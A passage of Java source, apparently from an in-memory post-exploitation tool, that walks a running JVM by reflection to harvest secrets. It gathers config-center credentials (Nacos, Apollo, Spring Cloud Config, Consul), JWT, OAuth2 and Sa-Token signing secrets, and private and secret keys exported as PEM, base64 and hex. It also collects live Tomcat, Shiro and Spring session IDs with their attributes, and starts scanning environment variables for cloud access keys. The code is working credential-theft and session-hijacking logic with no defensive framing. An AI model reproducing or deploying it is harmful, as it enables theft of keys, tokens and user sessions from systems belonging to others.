            putIfNonEmpty(meta, "namespace", firstString(getFieldVal(obj, "namespace"), getFieldVal(obj, "tenant")));
            putIfNonEmpty(meta, "group", stringVal(getFieldVal(obj, "group")));
            putIfNonEmpty(meta, "username", stringVal(getFieldVal(obj, "username")));
            putIfNonEmpty(meta, "password", stringVal(getFieldVal(obj, "password")));
            putIfNonEmpty(meta, "access_key", stringVal(getFieldVal(obj, "accessKey")));
            putIfNonEmpty(meta, "secret_key", stringVal(getFieldVal(obj, "secretKey")));
            if (!meta.isEmpty()) {
                Map item = new LinkedHashMap();
                item.put("category", "config_center");
                item.put("provider", "nacos");
                item.put("source", clsName);
                item.put("object_path", pathLabel);
                item.putAll(meta);
                addSecretItem(items, dedupKeys, filter, maxItems, truncated, item,
                        "cc:nacos:conn:" + clsName + ":" + meta.toString());
            }
        }
    }

    private static void extractApolloObject(Object obj, String pathLabel, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated) {
        String clsName = obj.getClass().getName();
        if (clsName.indexOf("RemoteConfigRepository") >= 0 || clsName.indexOf("DefaultConfig") >= 0
                || clsName.indexOf("LocalFileConfigRepository") >= 0) {
            String appId = firstString(getFieldVal(obj, "m_appId"), getFieldVal(obj, "appId"));
            String cluster = firstString(getFieldVal(obj, "m_cluster"), getFieldVal(obj, "cluster"));
            String ns = firstString(getFieldVal(obj, "m_namespace"), getFieldVal(obj, "namespace"));
            Object propsRef = firstNonNull(getFieldVal(obj, "m_configProperties"), getFieldVal(obj, "m_fileProperties"));
            if (propsRef != null && propsRef.getClass().getName().indexOf("AtomicReference") >= 0) {
                propsRef = invokeNoArgSafe(propsRef, "get");
            }
            Map entries = new LinkedHashMap();
            if (propsRef instanceof Properties) {
                Properties p = (Properties) propsRef;
                for (Iterator it = p.entrySet().iterator(); it.hasNext();) {
                    Map.Entry e = (Map.Entry) it.next();
                    entries.put(String.valueOf(e.getKey()), safePlaintext(e.getValue()));
                }
            } else {
                Object cfgCache = getFieldVal(obj, "m_configCache");
                if (cfgCache != null && cfgCache.getClass().getName().indexOf("AtomicReference") >= 0) {
                    cfgCache = invokeNoArgSafe(cfgCache, "get");
                }
                if (cfgCache != null) {
                    Object cfgMap = getFieldVal(cfgCache, "configurations");
                    if (cfgMap instanceof Map) {
                        for (Iterator it = ((Map) cfgMap).entrySet().iterator(); it.hasNext();) {
                            Map.Entry e = (Map.Entry) it.next();
                            entries.put(String.valueOf(e.getKey()), safePlaintext(e.getValue()));
                        }
                    }
                }
            }
            if (!entries.isEmpty() || ns.length() > 0 || appId.length() > 0) {
                Map item = new LinkedHashMap();
                item.put("category", "config_center");
                item.put("provider", "apollo");
                item.put("source", clsName);
                item.put("object_path", pathLabel);
                putIfNonEmpty(item, "app_id", appId);
                putIfNonEmpty(item, "cluster", cluster);
                putIfNonEmpty(item, "namespace", ns);
                item.put("entries", entries);
                item.put("entry_count", String.valueOf(entries.size()));
                addSecretItem(items, dedupKeys, filter, maxItems, truncated, item,
                        "cc:apollo:" + clsName + ":" + appId + ":" + ns + ":" + entries.size());
            }
        }
        if (clsName.indexOf("DefaultConfigManager") >= 0) {
            Object cfgs = getFieldVal(obj, "m_configs");
            if (cfgs instanceof Map) {
                for (Iterator it = ((Map) cfgs).entrySet().iterator(); it.hasNext() && !truncated[0];) {
                    Map.Entry e = (Map.Entry) it.next();
                    extractApolloObject(e.getValue(), pathLabel + "[" + e.getKey() + "]", items, dedupKeys, filter, maxItems, truncated);
                }
            }
        }
    }

    private static void extractSpringCloudConfigObject(Object obj, String pathLabel, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated) {
        Map meta = new LinkedHashMap();
        putIfNonEmpty(meta, "uri", firstString(getFieldVal(obj, "uri"), invokeNoArgSafe(obj, "getUri")));
        putIfNonEmpty(meta, "username", firstString(getFieldVal(obj, "username"), invokeNoArgSafe(obj, "getUsername")));
        putIfNonEmpty(meta, "password", firstString(getFieldVal(obj, "password"), invokeNoArgSafe(obj, "getPassword")));
        putIfNonEmpty(meta, "token", firstString(getFieldVal(obj, "token"), invokeNoArgSafe(obj, "getToken")));
        putIfNonEmpty(meta, "name", firstString(getFieldVal(obj, "name"), invokeNoArgSafe(obj, "getName")));
        putIfNonEmpty(meta, "profile", firstString(getFieldVal(obj, "profile"), invokeNoArgSafe(obj, "getProfile")));
        putIfNonEmpty(meta, "label", firstString(getFieldVal(obj, "label"), invokeNoArgSafe(obj, "getLabel")));
        if (!meta.isEmpty()) {
            Map item = new LinkedHashMap();
            item.put("category", "config_center");
            item.put("provider", "spring_cloud_config");
            item.put("source", obj.getClass().getName());
            item.put("object_path", pathLabel);
            item.putAll(meta);
            addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "cc:scc:" + meta.toString());
        }
    }

    private static void extractConsulObject(Object obj, String pathLabel, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated) {
        Map meta = new LinkedHashMap();
        putIfNonEmpty(meta, "host", firstString(getFieldVal(obj, "host"), invokeNoArgSafe(obj, "getHost")));
        putIfNonEmpty(meta, "port", firstString(getFieldVal(obj, "port"), invokeNoArgSafe(obj, "getPort")));
        putIfNonEmpty(meta, "acl_token", firstString(getFieldVal(obj, "aclToken"), getFieldVal(obj, "token")));
        putIfNonEmpty(meta, "datacenter", firstString(getFieldVal(obj, "datacenter"), invokeNoArgSafe(obj, "getDatacenter")));
        putIfNonEmpty(meta, "scheme", firstString(getFieldVal(obj, "scheme"), invokeNoArgSafe(obj, "getScheme")));
        if (!meta.isEmpty()) {
            Map item = new LinkedHashMap();
            item.put("category", "config_center");
            item.put("provider", "consul");
            item.put("source", obj.getClass().getName());
            item.put("object_path", pathLabel);
            item.putAll(meta);
            addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "cc:consul:" + meta.toString());
        }
    }

    // ==================== Category 3: jwt / OAuth2 / Sa-Token ====================

    private static void scanJwtAndAuthSecrets(IdentityHashMap loaders, List environments, List beans, List items,
            Set dedupKeys, String filter, int maxItems, boolean[] truncated) {
        // 3a. SaManager static config across all ClassLoaders
        for (Iterator it = loaders.keySet().iterator(); it.hasNext() && !truncated[0];) {
            ClassLoader cl = (ClassLoader) it.next();
            Class saMgr = findLoadedClass(cl, "cn.dev33.satoken.SaManager");
            if (saMgr == null) continue;
            try {
                Object cfg = saMgr.getMethod("getConfig", new Class[0]).invoke(null, new Object[0]);
                if (cfg != null) {
                    extractSaTokenConfig(cfg, "SaManager.getConfig()", items, dedupKeys, filter, maxItems, truncated);
                }
            } catch (Throwable ignored) {}
        }

        // 3b. Spring Environment properties related to JWT / OAuth2 / Sa-Token
        for (int i = 0; i < environments.size() && !truncated[0]; i++) {
            Object[] entry = (Object[]) environments.get(i);
            String ctxLabel = (String) entry[0];
            Object env = entry[1];
            try {
                Object sourcesObj = invokeNoArg(env, "getPropertySources");
                if (!(sourcesObj instanceof Iterable)) continue;
                for (Iterator it = ((Iterable) sourcesObj).iterator(); it.hasNext() && !truncated[0];) {
                    Object ps = it.next();
                    Map entries = readPropertySourceMap(ps);
                    for (Iterator eit = entries.entrySet().iterator(); eit.hasNext() && !truncated[0];) {
                        Map.Entry pe = (Map.Entry) eit.next();
                        String k = String.valueOf(pe.getKey());
                        String kl = k.toLowerCase(Locale.ENGLISH);
                        if (isJwtOrAuthPropKey(kl)) {
                            Map item = new LinkedHashMap();
                            item.put("category", "jwt");
                            item.put("kind", classifyJwtPropKind(kl));
                            item.put("source", "spring_env");
                            item.put("context", ctxLabel);
                            item.put("key", k);
                            item.put("secret", safePlaintext(pe.getValue()));
                            addSecretItem(items, dedupKeys, filter, maxItems, truncated, item,
                                    "jwt:env:" + ctxLabel + ":" + k + ":" + item.get("secret"));
                        }
                    }
                }
            } catch (Throwable ignored) {}
        }

        // 3c. Traverse beans for JJWT, auth0 java-jwt, Nimbus, Spring OAuth2, Sa-Token, SecretKey, PrivateKey
        IdentityHashMap visited = new IdentityHashMap();
        List queue = new ArrayList();
        for (int i = 0; i < beans.size(); i++) {
            Object[] b = (Object[]) beans.get(i);
            queue.add(new Object[]{b[0] + ":" + b[1], b[2], new Integer(0)});
            if (b[2] != null) {
                enqueueChildFields(b[2], b[0] + ":" + b[1], 1, queue);
            }
        }
        int inspected = 0;
        while (!queue.isEmpty() && inspected < MAX_TRAVERSE_OBJECTS && !truncated[0]) {
            Object[] node = (Object[]) queue.remove(0);
            String pathLabel = (String) node[0];
            Object obj = node[1];
            int depth = ((Integer) node[2]).intValue();
            if (obj == null || visited.containsKey(obj)) continue;
            visited.put(obj, Boolean.TRUE);
            inspected++;

            String clsName = obj.getClass().getName();
            String lower = clsName.toLowerCase(Locale.ENGLISH);

            if (lower.indexOf("satokenconfig") >= 0 || lower.indexOf("sa-token") >= 0) {
                extractSaTokenConfig(obj, pathLabel, items, dedupKeys, filter, maxItems, truncated);
            }
            if (lower.indexOf("clientregistration") >= 0 || lower.indexOf("registeredclient") >= 0
                    || lower.indexOf("clientdetails") >= 0 || lower.indexOf("oauth2clientproperties") >= 0) {
                extractOAuth2Object(obj, pathLabel, items, dedupKeys, filter, maxItems, truncated);
            }
            if (obj instanceof SecretKey || obj instanceof PrivateKey) {
                extractCryptoKeyObject((Key) obj, pathLabel, "crypto_key", items, dedupKeys, filter, maxItems, truncated);
            }
            if (lower.indexOf("jsonwebtoken") >= 0 || lower.indexOf("auth0.jwt") >= 0
                    || lower.indexOf("nimbusds") >= 0 || lower.indexOf("jwt") >= 0
                    || lower.indexOf("signer") >= 0 || lower.indexOf("verifier") >= 0) {
                extractJwtLibraryObject(obj, pathLabel, items, dedupKeys, filter, maxItems, truncated);
            }

            if (depth < MAX_TRAVERSE_DEPTH && shouldTraverseAuthObject(lower)) {
                enqueueChildFields(obj, pathLabel, depth + 1, queue);
            }
        }
    }

    private static boolean isJwtOrAuthPropKey(String kl) {
        return kl.indexOf("jwt") >= 0
                || kl.indexOf("sa-token") >= 0
                || kl.indexOf("satoken") >= 0
                || kl.indexOf("client-secret") >= 0
                || kl.indexOf("client_secret") >= 0
                || kl.indexOf("clientsecret") >= 0
                || kl.indexOf("oauth2") >= 0
                || kl.indexOf("signing-key") >= 0
                || kl.indexOf("signing.key") >= 0
                || kl.indexOf("hmac") >= 0
                || (kl.indexOf("token") >= 0 && (kl.indexOf("secret") >= 0 || kl.indexOf("key") >= 0));
    }

    private static String classifyJwtPropKind(String kl) {
        if (kl.indexOf("satoken") >= 0 || kl.indexOf("sa-token") >= 0) return "sa_token";
        if (kl.indexOf("oauth2") >= 0 || kl.indexOf("client-secret") >= 0 || kl.indexOf("client_secret") >= 0 || kl.indexOf("clientsecret") >= 0) return "oauth2_client";
        return "jwt_secret";
    }

    private static void extractSaTokenConfig(Object cfg, String pathLabel, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated) {
        String jwtSecret = firstString(invokeNoArgSafe(cfg, "getJwtSecretKey"), getFieldVal(cfg, "jwtSecretKey"));
        String tokenName = firstString(invokeNoArgSafe(cfg, "getTokenName"), getFieldVal(cfg, "tokenName"));
        String tokenStyle = firstString(invokeNoArgSafe(cfg, "getTokenStyle"), getFieldVal(cfg, "tokenStyle"));
        String tokenPrefix = firstString(invokeNoArgSafe(cfg, "getTokenPrefix"), getFieldVal(cfg, "tokenPrefix"));
        if (jwtSecret.length() > 0 || tokenName.length() > 0) {
            Map item = new LinkedHashMap();
            item.put("category", "jwt");
            item.put("kind", "sa_token");
            item.put("source", cfg.getClass().getName());
            item.put("object_path", pathLabel);
            putIfNonEmpty(item, "token_name", tokenName);
            putIfNonEmpty(item, "token_style", tokenStyle);
            putIfNonEmpty(item, "token_prefix", tokenPrefix);
            putIfNonEmpty(item, "secret", jwtSecret);
            addSecretItem(items, dedupKeys, filter, maxItems, truncated, item,
                    "jwt:satoken:" + tokenName + ":" + jwtSecret);
        }
    }

    private static void extractOAuth2Object(Object obj, String pathLabel, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated) {
        String clsName = obj.getClass().getName();
        if (clsName.endsWith(".InMemoryClientRegistrationRepository")) {
            Object regs = getFieldVal(obj, "registrations");
            if (regs instanceof Map) {
                for (Iterator it = ((Map) regs).values().iterator(); it.hasNext() && !truncated[0];) {
                    extractOAuth2Object(it.next(), pathLabel + ".registrations", items, dedupKeys, filter, maxItems, truncated);
                }
                return;
            }
        }
        String clientId = firstString(invokeNoArgSafe(obj, "getClientId"), getFieldVal(obj, "clientId"));
        String clientSecret = firstString(invokeNoArgSafe(obj, "getClientSecret"), getFieldVal(obj, "clientSecret"));
        String regId = firstString(invokeNoArgSafe(obj, "getRegistrationId"), getFieldVal(obj, "registrationId"));
        if (clientId.length() > 0 || clientSecret.length() > 0) {
            Map item = new LinkedHashMap();
            item.put("category", "jwt");
            item.put("kind", "oauth2_client");
            item.put("source", clsName);
            item.put("object_path", pathLabel);
            putIfNonEmpty(item, "registration_id", regId);
            putIfNonEmpty(item, "client_id", clientId);
            putIfNonEmpty(item, "client_secret", clientSecret);
            item.put("secret", clientSecret);
            addSecretItem(items, dedupKeys, filter, maxItems, truncated, item,
                    "jwt:oauth2:" + regId + ":" + clientId + ":" + clientSecret);
        }
        Object regMap = getFieldVal(obj, "registration");
        if (regMap instanceof Map) {
            for (Iterator it = ((Map) regMap).entrySet().iterator(); it.hasNext() && !truncated[0];) {
                Map.Entry e = (Map.Entry) it.next();
                extractOAuth2Object(e.getValue(), pathLabel + "[" + e.getKey() + "]", items, dedupKeys, filter, maxItems, truncated);
            }
        }
    }

    private static void extractCryptoKeyObject(Key key, String pathLabel, String kind, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated) {
        byte[] encoded = null;
        try { encoded = key.getEncoded(); } catch (Throwable ignored) {}
        String alg = "";
        try { alg = key.getAlgorithm(); } catch (Throwable ignored) {}
        String fmt = "";
        try { fmt = key.getFormat(); } catch (Throwable ignored) {}
        if (encoded == null || encoded.length == 0) return;

        Map item = new LinkedHashMap();
        item.put("category", "jwt");
        item.put("kind", kind);
        item.put("source", key.getClass().getName());
        item.put("object_path", pathLabel);
        item.put("algorithm", alg);
        item.put("format", fmt);
        String b64 = base64Encode(encoded);
        item.put("key_base64", b64);
        item.put("key_hex", hexEncode(encoded));
        if (key instanceof PrivateKey) {
            item.put("secret", "-----BEGIN PRIVATE KEY-----\n" + b64 + "\n-----END PRIVATE KEY-----");
        } else {
            String utf8 = tryPrintableUtf8(encoded);
            item.put("secret", utf8 != null ? utf8 : b64);
            if (utf8 != null) item.put("key_utf8", utf8);
        }
        addSecretItem(items, dedupKeys, filter, maxItems, truncated, item,
                "jwt:key:" + alg + ":" + b64);
    }

    private static void extractJwtLibraryObject(Object obj, String pathLabel, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated) {
        String clsName = obj.getClass().getName();
        // Nimbus OctetSequenceKey / RSAKey / ECKey / MACSigner / RSASSASigner
        if (clsName.indexOf("nimbusds") >= 0) {
            Object jsonObj = invokeNoArgSafe(obj, "toJSONString");
            if (jsonObj != null) {
                Map item = new LinkedHashMap();
                item.put("category", "jwt");
                item.put("kind", "nimbus_jwk");
                item.put("source", clsName);
                item.put("object_path", pathLabel);
                item.put("secret", safePlaintext(jsonObj));
                addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "jwt:nimbus:" + item.get("secret"));
            }
            Object secBytes = firstNonNull(invokeNoArgSafe(obj, "getSecret"), getFieldVal(obj, "secret"));
            if (secBytes instanceof byte[]) {
                byte[] b = (byte[]) secBytes;
                String b64 = base64Encode(b);
                String utf8 = tryPrintableUtf8(b);
                Map item = new LinkedHashMap();
                item.put("category", "jwt");
                item.put("kind", "nimbus_mac_secret");
                item.put("source", clsName);
                item.put("object_path", pathLabel);
                item.put("key_base64", b64);
                item.put("secret", utf8 != null ? utf8 : b64);
                addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "jwt:nimbus_mac:" + b64);
            }
        }
        // auth0 / jjwt / custom JWT helpers: check common secret fields
        String[] secretFields = new String[]{"secret", "secretKey", "jwtSecret", "signingKey", "keyBytes", "key"};
        for (int i = 0; i < secretFields.length && !truncated[0]; i++) {
            Object val = getFieldVal(obj, secretFields[i]);
            if (val == null) continue;
            if (val instanceof Key) {
                extractCryptoKeyObject((Key) val, pathLabel + "." + secretFields[i], "jwt_key", items, dedupKeys, filter, maxItems, truncated);
            } else if (val instanceof byte[]) {
                byte[] b = (byte[]) val;
                if (b.length > 0) {
                    String b64 = base64Encode(b);
                    String utf8 = tryPrintableUtf8(b);
                    Map item = new LinkedHashMap();
                    item.put("category", "jwt");
                    item.put("kind", "jwt_secret_bytes");
                    item.put("source", clsName);
                    item.put("object_path", pathLabel + "." + secretFields[i]);
                    item.put("key_base64", b64);
                    item.put("secret", utf8 != null ? utf8 : b64);
                    addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "jwt:bytes:" + b64);
                }
            } else if (val instanceof String && ((String) val).length() > 0) {
                Map item = new LinkedHashMap();
                item.put("category", "jwt");
                item.put("kind", "jwt_secret_string");
                item.put("source", clsName);
                item.put("object_path", pathLabel + "." + secretFields[i]);
                item.put("secret", safePlaintext(val));
                addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "jwt:str:" + item.get("secret"));
            }
        }
    }

    // ==================== Category 4: session (Tomcat / Shiro / Spring Session) ====================

    private static void scanSessions(IdentityHashMap loaders, IdentityHashMap appContexts, IdentityHashMap servletContexts,
            List beans, List items, Set dedupKeys, String filter, int maxItems, boolean[] truncated) {
        IdentityHashMap seenManagers = new IdentityHashMap();

        // 4a. Tomcat Managers via MBeanServer, WebappClassLoaderBase, or Spring TomcatWebServer
        try {
            List servers = new ArrayList();
            ArrayList found = MBeanServerFactory.findMBeanServer(null);
            if (found != null) servers.addAll(found);
            MBeanServer plat = java.lang.management.ManagementFactory.getPlatformMBeanServer();
            if (plat != null && !servers.contains(plat)) servers.add(plat);
            for (int s = 0; s < servers.size(); s++) {
                MBeanServer mbs = (MBeanServer) servers.get(s);
                try {
                    Set insts = mbs.queryMBeans(new ObjectName("*:type=Manager,*"), null);
                    for (Iterator it = insts.iterator(); it.hasNext();) {
                        ObjectInstance oi = (ObjectInstance) it.next();
                        Object mgr = unwrapMBeanObject(mbs, oi.getObjectName());
                        if (mgr != null && !seenManagers.containsKey(mgr)) {
                            seenManagers.put(mgr, Boolean.TRUE);
                            extractTomcatManagerSessions(mgr, "mbean:" + oi.getObjectName().getCanonicalName(), items, dedupKeys, filter, maxItems, truncated);
                        }
                    }
                } catch (Throwable ignored) {}
            }
        } catch (Throwable ignored) {}

        for (Iterator it = loaders.keySet().iterator(); it.hasNext();) {
            ClassLoader cl = (ClassLoader) it.next();
            try {
                if (cl.getClass().getName().indexOf("WebappClassLoader") >= 0) {
                    Object res = invokeNoArg(cl, "getResources");
                    Object ctx = res != null ? invokeNoArg(res, "getContext") : null;
                    Object mgr = ctx != null ? invokeNoArg(ctx, "getManager") : null;
                    if (mgr != null && !seenManagers.containsKey(mgr)) {
                        seenManagers.put(mgr, Boolean.TRUE);
                        extractTomcatManagerSessions(mgr, "tomcat_loader", items, dedupKeys, filter, maxItems, truncated);
                    }
                }
            } catch (Throwable ignored) {}
            // Shiro SecurityUtils static SecurityManager
            try {
                Class su = findLoadedClass(cl, "org.apache.shiro.SecurityUtils");
                if (su != null) {
                    Object sm = readStaticField(su, "securityManager");
                    if (sm != null && !seenManagers.containsKey(sm)) {
                        seenManagers.put(sm, Boolean.TRUE);
                        extractShiroSessionsFromObject(sm, "shiro_security_utils", items, dedupKeys, filter, maxItems, truncated);
                    }
                }
            } catch (Throwable ignored) {}
        }

        // ApplicationContext -> webServer (Spring Boot embedded Tomcat)
        for (Iterator it = appContexts.keySet().iterator(); it.hasNext();) {
            Object ac = it.next();
            Object ws = firstNonNull(invokeNoArgSafe(ac, "getWebServer"), getFieldVal(ac, "webServer"));
            if (ws != null) {
                Object tomcat = firstNonNull(invokeNoArgSafe(ws, "getTomcat"), getFieldVal(ws, "tomcat"));
                if (tomcat != null) {
                    Object hostObj = invokeNoArgSafe(tomcat, "getHost");
                    Object children = hostObj != null ? invokeNoArgSafe(hostObj, "findChildren") : null;
                    if (children instanceof Object[]) {
                        Object[] arr = (Object[]) children;
                        for (int c = 0; c < arr.length; c++) {
                            Object mgr = invokeNoArgSafe(arr[c], "getManager");
                            if (mgr != null && !seenManagers.containsKey(mgr)) {
                                seenManagers.put(mgr, Boolean.TRUE);
                                extractTomcatManagerSessions(mgr, "embedded_tomcat", items, dedupKeys, filter, maxItems, truncated);
                            }
                        }
                    }
                }
            }
        }

        // ServletContext -> Tomcat ApplicationContext -> StandardContext -> Manager
        for (Iterator it = servletContexts.keySet().iterator(); it.hasNext();) {
            Object sc = it.next();
            Object innerCtx = getFieldVal(sc, "context");
            if (innerCtx != null) {
                Object mgr = invokeNoArgSafe(innerCtx, "getManager");
                if (mgr != null && !seenManagers.containsKey(mgr)) {
                    seenManagers.put(mgr, Boolean.TRUE);
                    extractTomcatManagerSessions(mgr, "servlet_context", items, dedupKeys, filter, maxItems, truncated);
                }
            }
        }

        // 4b. Beans for Tomcat Manager / Shiro SessionDAO / Spring SessionRepository
        for (int i = 0; i < beans.size() && !truncated[0]; i++) {
            Object[] b = (Object[]) beans.get(i);
            String pathLabel = b[0] + ":" + b[1];
            Object bean = b[2];
            String clsName = bean.getClass().getName();
            String lower = clsName.toLowerCase(Locale.ENGLISH);
            if (lower.indexOf("manager") >= 0 && getFieldVal(bean, "sessions") instanceof Map) {
                if (!seenManagers.containsKey(bean)) {
                    seenManagers.put(bean, Boolean.TRUE);
                    extractTomcatManagerSessions(bean, pathLabel, items, dedupKeys, filter, maxItems, truncated);
                }
            }
            if (lower.indexOf("shiro") >= 0 || lower.indexOf("sessiondao") >= 0 || lower.indexOf("sessionmanager") >= 0) {
                extractShiroSessionsFromObject(bean, pathLabel, items, dedupKeys, filter, maxItems, truncated);
            }
            if (lower.indexOf("sessionrepository") >= 0 || implementsInterfaceNamed(bean.getClass(), "org.springframework.session.SessionRepository")) {
                extractSpringSessionRepository(bean, pathLabel, items, dedupKeys, filter, maxItems, truncated);
            }
        }
    }

    private static void extractTomcatManagerSessions(Object mgr, String sourceLabel, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated) {
        Object sessionsObj = getFieldVal(mgr, "sessions");
        Collection list = null;
        if (sessionsObj instanceof Map) {
            list = ((Map) sessionsObj).values();
        } else {
            Object arrObj = invokeNoArgSafe(mgr, "findSessions");
            if (arrObj instanceof Object[]) {
                list = new ArrayList();
                Object[] arr = (Object[]) arrObj;
                for (int i = 0; i < arr.length; i++) list.add(arr[i]);
            }
        }
        if (list == null) return;
        for (Iterator it = list.iterator(); it.hasNext() && !truncated[0];) {
            Object sess = it.next();
            if (sess == null) continue;
            String sid = firstString(invokeNoArgSafe(sess, "getIdInternal"), invokeNoArgSafe(sess, "getId"));
            if (sid.length() == 0) sid = stringVal(getFieldVal(sess, "id"));
            Object valid = invokeNoArgSafe(sess, "isValid");
            Object principal = firstNonNull(invokeNoArgSafe(sess, "getPrincipal"), getFieldVal(sess, "principal"));
            Map attrs = extractSessionAttributesMap(sess);
            Map item = new LinkedHashMap();
            item.put("category", "session");
            item.put("provider", "tomcat");
            item.put("source", sourceLabel);
            item.put("session_id", sid);
            if (valid != null) item.put("valid", String.valueOf(valid));
            if (principal != null) item.put("principal", safePlaintext(principal));
            putIfNonEmpty(item, "creation_time", stringVal(invokeNoArgSafe(sess, "getCreationTime")));
            putIfNonEmpty(item, "last_accessed_time", stringVal(invokeNoArgSafe(sess, "getLastAccessedTime")));
            item.put("attributes", attrs);
            addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "session:tomcat:" + sid);
        }
    }

    private static void extractShiroSessionsFromObject(Object obj, String sourceLabel, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated) {
        Object dao = null;
        if (implementsInterfaceNamed(obj.getClass(), "org.apache.shiro.session.mgt.eis.SessionDAO")) {
            dao = obj;
        } else {
            Object sm = firstNonNull(invokeNoArgSafe(obj, "getSessionManager"), getFieldVal(obj, "sessionManager"));
            if (sm == null) sm = obj;
            dao = firstNonNull(invokeNoArgSafe(sm, "getSessionDAO"), getFieldVal(sm, "sessionDAO"));
        }
        if (dao == null) return;
        Object active = invokeNoArgSafe(dao, "getActiveSessions");
        if (!(active instanceof Collection)) return;
        for (Iterator it = ((Collection) active).iterator(); it.hasNext() && !truncated[0];) {
            Object sess = it.next();
            if (sess == null) continue;
            String sid = stringVal(invokeNoArgSafe(sess, "getId"));
            String host = stringVal(invokeNoArgSafe(sess, "getHost"));
            Map attrs = new LinkedHashMap();
            String principal = "";
            Object keys = invokeNoArgSafe(sess, "getAttributeKeys");
            if (keys instanceof Collection) {
                for (Iterator kit = ((Collection) keys).iterator(); kit.hasNext();) {
                    Object k = kit.next();
                    Object v = invokeMethodSafe(sess, "getAttribute", new Class[]{Object.class}, new Object[]{k});
                    String ks = String.valueOf(k);
                    String vs = safePlaintext(v);
                    attrs.put(ks, vs);
                    if (ks.indexOf("PRINCIPALS_SESSION_KEY") >= 0 && vs.length() > 0) {
                        principal = vs;
                    }
                }
            }
            Map item = new LinkedHashMap();
            item.put("category", "session");
            item.put("provider", "shiro");
            item.put("source", sourceLabel);
            item.put("session_id", sid);
            putIfNonEmpty(item, "host", host);
            putIfNonEmpty(item, "principal", principal);
            putIfNonEmpty(item, "start_timestamp", stringVal(invokeNoArgSafe(sess, "getStartTimestamp")));
            putIfNonEmpty(item, "last_access_time", stringVal(invokeNoArgSafe(sess, "getLastAccessTime")));
            item.put("attributes", attrs);
            addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "session:shiro:" + sid);
        }
    }

    private static void extractSpringSessionRepository(Object repo, String sourceLabel, List items, Set dedupKeys,
            String filter, int maxItems, boolean[] truncated) {
        Object sessionsObj = firstNonNull(getFieldVal(repo, "sessions"), getFieldVal(repo, "sessionMap"));
        if (sessionsObj instanceof Map) {
            for (Iterator it = ((Map) sessionsObj).values().iterator(); it.hasNext() && !truncated[0];) {
                Object sess = it.next();
                if (sess == null) continue;
                String sid = stringVal(invokeNoArgSafe(sess, "getId"));
                Map attrs = new LinkedHashMap();
                Object attrNames = invokeNoArgSafe(sess, "getAttributeNames");
                if (attrNames instanceof Set) {
                    for (Iterator ait = ((Set) attrNames).iterator(); ait.hasNext();) {
                        String an = String.valueOf(ait.next());
                        Object av = invokeMethodSafe(sess, "getAttribute", new Class[]{String.class}, new Object[]{an});
                        attrs.put(an, safePlaintext(av));
                    }
                }
                Map item = new LinkedHashMap();
                item.put("category", "session");
                item.put("provider", "spring_session");
                item.put("source", sourceLabel);
                item.put("session_id", sid);
                putIfNonEmpty(item, "creation_time", stringVal(invokeNoArgSafe(sess, "getCreationTime")));
                putIfNonEmpty(item, "last_accessed_time", stringVal(invokeNoArgSafe(sess, "getLastAccessedTime")));
                item.put("attributes", attrs);
                addSecretItem(items, dedupKeys, filter, maxItems, truncated, item, "session:spring:" + sid);
            }
        }
    }

    private static Map extractSessionAttributesMap(Object sess) {
        Map attrs = new LinkedHashMap();
        Object raw = getFieldVal(sess, "attributes");
        if (raw instanceof Map) {
            for (Iterator it = ((Map) raw).entrySet().iterator(); it.hasNext();) {
                Map.Entry e = (Map.Entry) it.next();
                attrs.put(String.valueOf(e.getKey()), safePlaintext(e.getValue()));
            }
            return attrs;
        }
        try {
            Object names = invokeNoArg(sess, "getAttributeNames");
            if (names instanceof Enumeration) {
                Enumeration en = (Enumeration) names;
                while (en.hasMoreElements()) {
                    String n = String.valueOf(en.nextElement());
                    Object v = invokeMethod(sess, "getAttribute", new Class[]{String.class}, new Object[]{n});
                    attrs.put(n, safePlaintext(v));
                }
            }
        } catch (Throwable ignored) {}
        return attrs;
    }

    // ==================== Category 5: cloud_aksk (Aliyun / AWS / Tencent / Huawei / MinIO) ====================

    private static void scanCloudCredentials(IdentityHashMap loaders, List environments, List beans, List items,
            Set dedupKeys, String filter, int maxItems, boolean[] truncated) {
        // 5a. Process Env & System/Spring Properties grouped by provider
        Map sysEnv = System.getenv();
        scanCloudKeyValuePairs(sysEnv, "process_env", items, dedupKeys, filter, maxItems, truncated);

        Map sysPropsMap = new LinkedHashMap();
        for (Iterator it = System.getProperties().entrySet().iterator(); it.hasNext();) {
            Map.Entry e = (Map.Entry) it.next();
            sysPropsMap.put(String.valueOf(e.getKey()), safePlaintext(e.getValue()));
        }
        scanCloudKeyValuePairs(sysPropsMap, "system_property", items, dedupKeys, filter, maxItems, truncated);

        for (int i = 0; i < environments.size() && !truncated[0]; i++) {
            Object[] entry = (Object[]) environments.get(i);
            Object env = entry[1];
            try {
                Object sourcesObj = invokeNoArg(env, "getPropertySources");
                if (!(sourcesObj instanceof Iterable)) continue;
                for (Iterator it = ((Iterable) sourcesObj).iterator(); it.hasNext() && !truncated[0];) {
                    Map psMap = readPropertySourceMap(it.next());
                    scanCloudKeyValuePairs(psMap, "spring_env:" + entry[0], items, dedupKeys, filter, maxItems, truncated);
                }
            } catch (Throwable ignored) {}
        }

        // 5b. Live SDK clients & credential providers in Spring Beans
        IdentityHashMap visited = new IdentityHashMap();
        List queue = new ArrayList();
        for (int i = 0; i < beans.size(); i++) {
            Object[] b = (Object[]) beans.get(i);
            queue.add(new Object[]{b[0] + ":" + b[1], b[2], new Integer(0)});
            if (b[2] != null) {
                enqueueChildFields(b[2], b[0] + ":" + b[1], 1, queue);
            }
        }
        int inspected = 0;
        while (!queue.isEmpty() && inspected < MAX_TRAVERSE_OBJECTS && !truncated[0]) {
            Object[] node = (Object[]) queue.remove(0);
            String pathLabel = (String) node[0];
            Object obj = node[1];
            int depth = ((Integer) node[2]).intValue();
